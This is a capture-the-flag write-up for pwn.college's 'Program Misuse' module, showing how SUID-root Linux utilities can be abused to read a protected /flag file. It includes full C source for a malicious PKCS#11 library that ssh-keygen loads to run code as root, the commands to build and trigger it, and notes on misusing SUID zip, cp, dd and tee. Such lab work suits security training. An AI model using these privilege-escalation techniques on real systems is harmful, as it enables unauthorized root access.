# Program Misuse

> **Module:** [Program Misuse](https://pwn.college/fundamentals/program-misuse/) · **Dojo:** [Fundamentals](https://pwn.college/fundamentals/)

Exploiting SUID-privileged standard Linux utilities to read `/flag` when normal file permissions block direct access.

---

## 1. `ssh-keygen` PKCS#11 Shared Library (`lib.so`)

When `ssh-keygen` runs with SUID root, `-D <pkcs11>` loads a user-supplied shared object via `dlopen()` and executes `C_GetFunctionList()`. Compiling a minimal C library that defines `C_GetFunctionList()` runs arbitrary code as root before `ssh-keygen` checks anything else.

Saved source compiled to `/home/hacker/lib.so`:

```c
#include <stdio.h>

void C_GetFunctionList()
{
    FILE *fd;

    char filename[] = "/flag";
    char c = 0;

    fd = fopen(filename, "r");

    while ((c = fgetc(fd)) != EOF)
        printf("%c", c);

    fclose(fd);
}
```

### Build & Exploit

```bash
gcc -shared -fPIC lib.c -o lib.so
ssh-keygen -D ./lib.so
```

---

## 2. Archive & Output Redirection Artifacts (`flag.zip`, `outputfile`, `text`)

Additional Program Misuse artifacts preserved in `/home/hacker` (September 22–23, 2026):

- **`flag.zip` & `flag`:** Archiving `/flag` using an SUID `zip` (or `tar`/`genisoimage`) utility with store compression (`method=store`, 58 bytes) and extracting it into `/home/hacker/flag` owned by `hacker`.
- **`outputfile` & `text`:** Flag output captures (`58` bytes each, `pwn.college{...}`) produced from file-writing / output-redirecting SUID utilities (e.g., `cp`, `dd`, `tee`, or `cat` variants).
